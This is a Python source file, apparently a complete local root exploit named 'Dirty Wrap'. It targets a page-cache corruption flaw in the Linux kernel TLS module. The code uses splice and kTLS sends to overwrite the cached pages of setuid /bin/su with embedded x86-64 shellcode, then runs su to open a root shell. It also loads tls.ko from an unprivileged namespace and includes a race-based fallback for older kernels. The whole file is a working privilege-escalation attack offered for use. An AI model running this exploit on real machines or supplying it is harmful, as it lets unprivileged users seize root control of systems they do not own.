#!/usr/bin/env python3
"""
SPDX-License-Identifier: MIT
Copyright (c) 2026 Juan Agustin Niccolini <juanagusnicco@gmail.com>

Dirty Wrap - a page cache corruption bug in the Linux tls module.

It overwrites the page-cache pages of a root-owned setuid binary (/bin/su) with
attacker chosen bytes by abusing sk_msg_clone()'s copy-cursor handling on the
software-kTLS send path. The write never marks the page dirty, so it is not
expected to reach disk; The exploit does no damage by itself but any program
that runs `su` next becomes root. Running `echo 3 > /proc/sys/vm/drop_caches` 
(or ordinary eviction) restores the original file exactly.

Two routes reach the same primitive:
  * deterministic - kernels >= 6.5 (those with splice_to_socket); tried first
  * race          - older kernels; a helper thread interleaves sends with the
                    splice to land the same scatterlist coalescing

Run as an unprivileged user. On success it exec()s /bin/su, which now begins
with our shellcode and opens a root shell. For authorized testing only.
"""
import os
import sys
import socket
import ctypes
import threading
import subprocess
import errno

# --- Linux socket option / flag constants -----------------------------------
# Python's socket/os modules don't expose most of these, so the Linux ABI
# numbers are pinned here (they differ on other platforms - e.g. macOS uses a
# different MSG_DONTWAIT - so we can't read them back from the host's modules).
SOL_TCP       = 6          # IPPROTO_TCP: the setsockopt level for TCP options
TCP_ULP       = 31         # attach a kernel upper-layer protocol to the socket
SOL_TLS       = 282        # setsockopt level for kTLS (linux/tls.h)
TLS_TX        = 1          # install the transmit-side crypto_info (linux/tls.h)
MSG_MORE      = 0x8000     # "more data coming": hold the TLS record open
MSG_DONTWAIT  = 0x40       # non-blocking recv
SPLICE_F_MORE = 4          # splice "more data coming": also holds the record open

# AES-GCM-128 crypto_info with an all-zero key: version = TLS 1.2 (0x0303),
# cipher_type = 51 (TLS_CIPHER_AES_GCM_128), then 37 zero bytes (iv/key/salt/seq).
# The key never matters - the record is corrupted on purpose, not decrypted.
TLS_CRYPTO_INFO = b"\x03\x03\x33" + bytes(37)

# 34-byte x86-64 shellcode written over the ELF entry point: setuid(0) then
# execve("/bin/sh"). The next run of /bin/su (setuid root) runs it as root.
PAYLOAD = bytes.fromhex(
    "31ff"                  # xor edi, edi
    "6a69" "58"             # push 0x69 ; pop rax   (__NR_setuid)
    "0f05"                  # syscall               -> setuid(0)
    "31d2"                  # xor edx, edx
    "52"                    # push rdx              (string terminator)
    "48b82f62696e2f736800"  # movabs rax, "/bin/sh\0"
    "50"                    # push rax
    "4889e7"                # mov rdi, rsp          (rdi = "/bin/sh")
    "52"                    # push rdx              (argv NULL)
    "57"                    # push rdi              (argv[0])
    "4889e6"                # mov rsi, rsp          (rsi = argv)
    "6a3b" "58"             # push 0x3b ; pop rax   (__NR_execve)
    "0f05"                  # syscall               -> execve("/bin/sh", argv, NULL)
)

# su lives at /bin/su or /usr/bin/su depending on the distro layout; the
# env var SU_TARGET overrides detection (e.g. for tests).
TARGET_CANDIDATES = ("/bin/su", "/usr/bin/su")
TARGET = os.environ.get("SU_TARGET") or next(
    (c for c in TARGET_CANDIDATES if os.path.exists(c)), None)
if TARGET is None:
    sys.exit("aucun binaire su trouve (%s)" % ", ".join(TARGET_CANDIDATES))

# Alpine/busybox: su est un lien vers /bin/busybox. Corrompre l'entry de
# busybox casserait tous ses applets (y compris /bin/sh -> boucle exec
# infinie du shellcode). Refus explicite au lieu d'un auto-destruct.
_real = os.path.realpath(TARGET)
if os.path.basename(_real).startswith("busybox"):
    sys.exit("TARGET %s resout vers busybox (%s): corruption refusee, "
             "set SU_TARGET vers un vrai setuid-su." % (TARGET, _real))

# Switch the GIL often so the race-route helper thread can interleave tightly.
sys.setswitchinterval(1e-6)

# splice()/vmsplice() are not exposed by the os module; call them through libc.
# use_errno=True lets us turn negative return codes into real OSErrors.
libc = ctypes.CDLL(None, use_errno=True)
_splice_raw = libc.splice
_vmsplice_raw = libc.vmsplice


def splice(*args):
    rc = _splice_raw(*args)
    if rc < 0:
        err = ctypes.get_errno()
        raise OSError(err, os.strerror(err) + " (splice)")
    return rc


def vmsplice(*args):
    rc = _vmsplice_raw(*args)
    if rc < 0:
        err = ctypes.get_errno()
        raise OSError(err, os.strerror(err) + " (vmsplice)")
    return rc

# --- open the target and locate the code to overwrite -----------------------
try:
    target = os.open(TARGET, os.O_RDONLY)
except OSError as e:
    sys.exit("%s inaccessible (%s): cible absente ou permissions refusees."
             % (TARGET, e))
# e_entry sits at offset 24 of the ELF64 header. For these (PIE) binaries the
# entry virtual address doubles as the file offset of the first code byte we
# patch, because the first PT_LOAD maps file offset 0 at vaddr 0.
entry_off = int.from_bytes(os.pread(target, 8, 24), "little")

# --- kTLS socket: loopback self-connect, then attach the TLS ULP ------------

def tls_module_loaded():
    """True if the tls ULP is currently usable on this kernel."""
    try:
        with open("/proc/modules") as f:
            if any(line.split()[0] == "tls" for line in f):
                return True
    except OSError:
        pass
    probe = socket.socket()
    try:
        probe.setsockopt(SOL_TCP, TCP_ULP, b"tls")
        return True
    except OSError:
        return False
    finally:
        probe.close()


def load_tls_module():
    """Bring up tls.ko by every available route; return True on success."""
    if tls_module_loaded():
        return True
    routes = []
    # 1) Direct modprobe (works when root, or if the user may load modules).
    routes.append(["modprobe", "tls"])
    # 2) Autoload via bonding dependency inside a fresh user+net namespace
    #    (unprivileged hosts). aa-exec variant first on Ubuntu/AppArmor.
    bond = "ip l a x type bond"
    routes.append(["aa-exec", "-p", "rpm", "unshare", "-Urn"] + bond.split())
    routes.append(["unshare", "-Urn"] + bond.split())
    for cmd in routes:
        try:
            subprocess.run(cmd, stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL, timeout=10)
        except (OSError, subprocess.TimeoutExpired):
            continue
        if tls_module_loaded():
            return True
    return False


def tls_diagnosis():
    """Best-effort explanation when tls is unavailable."""
    lines = ["kTLS (tls.ko) non disponible:"]
    try:
        with open("/proc/modules") as f:
            lines.append("  tls charge: %s" % any(
                l.split()[0] == "tls" for l in f))
    except OSError:
        lines.append("  /proc/modules illisible")
    try:
        with open("/proc/sys/kernel/unprivileged_userns_clone") as f:
            lines.append("  unprivileged_userns_clone = %s" % f.read().strip())
    except OSError:
        pass
    import glob
    mods = glob.glob("/lib/modules/%s/**/tls*.ko*" % os.uname().release,
                     recursive=True)
    lines.append("  modules tls trouves: %s" % (mods or "aucun - "
                 "CONFIG_TLS=n probable dans le kernel"))
    return "\n".join(lines)


sock = socket.socket()
sock.bind(("", 0))
sock.connect(sock.getsockname())
sock_fd = sock.fileno()

if not load_tls_module():
    sys.exit(tls_diagnosis() + "\n  -> charge tls.ko manuellement "
             "(sudo modprobe tls) ou utilise un kernel avec CONFIG_TLS=m.")

try:
    sock.setsockopt(SOL_TCP, TCP_ULP, b"tls")
    sock.setsockopt(SOL_TLS, TLS_TX, TLS_CRYPTO_INFO)
except OSError as e:
    sys.exit("Echec attach kTLS au socket: %s\n%s" % (e, tls_diagnosis()))

# --- plumbing ---------------------------------------------------------------
pipe_r, pipe_w = os.pipe()
sp_a, sp_b = socket.socketpair()      # source of the "adjacent" TCP bytes
sp_b_fd = sp_b.fileno()

# One-byte iovec for the race route's vmsplice (iovec{base = buf, len = 1}).
gadget_buf = ctypes.create_string_buffer(4096)
gadget_iov = (ctypes.c_void_p * 2)(ctypes.addressof(gadget_buf), 1)

# Shared state between the main thread and the race-route helper:
#   step        - handshake flag driving the helper
#   payload_box - the bytes the helper should send
step = [0]
payload_box = [b"\x90"]


def race_sender():
    """Race route helper: send on `sock` when the main thread cues it."""
    while True:
        if step[0] == 1:
            sock.send(payload_box[0][:1], MSG_MORE)   # first a single byte
            step[0] = 2
        elif step[0] == 3:
            sock.send(payload_box[0], MSG_MORE)       # then the full payload
            step[0] = 4


threading.Thread(target=race_sender, daemon=True).start()


def first_wrong_byte():
    """Index of the first payload byte not yet written, or -1 once fully written."""
    cur = os.pread(target, len(PAYLOAD), entry_off)
    return next((i for i in range(len(PAYLOAD)) if cur[i] != PAYLOAD[i]), -1)


# --- main overwrite loop ----------------------------------------------------
deterministic = True
pos = first_wrong_byte()
while pos >= 0:
    # Do at most one page's worth, and never straddle a page boundary.
    n = min(len(PAYLOAD) - pos, 4096 - (entry_off + pos) % 4096)

    if deterministic:
        # Splice the target's page-cache pages into a TLS record held open with
        # MSG_MORE, splice 16 adjacent TCP-sourced bytes so the next clone
        # coalesces instead of adding a new entry, then a MSG_MORE send() whose
        # payload lands on the stale copy cursor - i.e. onto the file pages.
        try:
            os.lseek(target, entry_off + pos, 0)
            splice(target, 0, pipe_w, 0, n, 0)
            splice(pipe_r, 0, sock_fd, 0, n, SPLICE_F_MORE)
            sp_a.send(16 * b"C")
            splice(sp_b_fd, 0, pipe_w, 0, 16, 0)
            splice(pipe_r, 0, sock_fd, 0, 16, SPLICE_F_MORE)
            sock.send(PAYLOAD[pos:pos + n], MSG_MORE)
        except OSError as e:
            # splice()/vmsplice() unavailable or refused: drop to the race route.
            if e.errno in (errno.ENOSYS, errno.EINVAL, errno.EOPNOTSUPP):
                deterministic = False
            else:
                raise
    if not deterministic:
        # Race route for kernels without splice_to_socket: the helper thread's
        # two sends interleave with the splices to produce the same coalescing.
        n = min(n, 15)
        filler = 16 - n
        payload_box[0] = b"\x90" + PAYLOAD[pos:pos + n]
        step[0] = 1
        try:
            guard = 0
            while step[0] != 2:
                guard += 1
                if guard > 10_000_000:
                    sys.exit("Race route bloquee: le thread d'aide ne repond pas.")
            sp_a.send(filler * b"C")
            os.lseek(target, entry_off + pos, 0)
            splice(target, 0, pipe_w, 0, n, 0)
            splice(sp_b_fd, 0, pipe_w, 0, filler, 0)
            vmsplice(pipe_w, gadget_iov, 1, 0)
            step[0] = 3
            splice(pipe_r, 0, sock_fd, 0, n + filler + 1, 0)
            guard = 0
            while step[0] != 4:
                guard += 1
                if guard > 10_000_000:
                    sys.exit("Race route bloquee: le thread d'aide ne repond pas.")
        except OSError as e:
            sys.exit("Les deux routes splice ont echoue (%s): kernel sans "
                     "splice_to_socket exploitable." % e)
        step[0] = 0

    # Flush the record, then drain anything readable without blocking.
    sock.send(b"Z")
    try:
        sock.recv(1 << 20, MSG_DONTWAIT)
    except OSError:
        pass

    # If the deterministic route made no progress this pass, drop to the race route.
    nxt = first_wrong_byte()
    if deterministic and nxt == pos:
        deterministic = False
    pos = nxt

# /bin/su's page cache now begins with our shellcode; exec it to get root.
try:
    os.execl(TARGET, TARGET)
except OSError as e:
    sys.exit("Page cache corrompue mais exec de %s impossible: %s" % (TARGET, e))
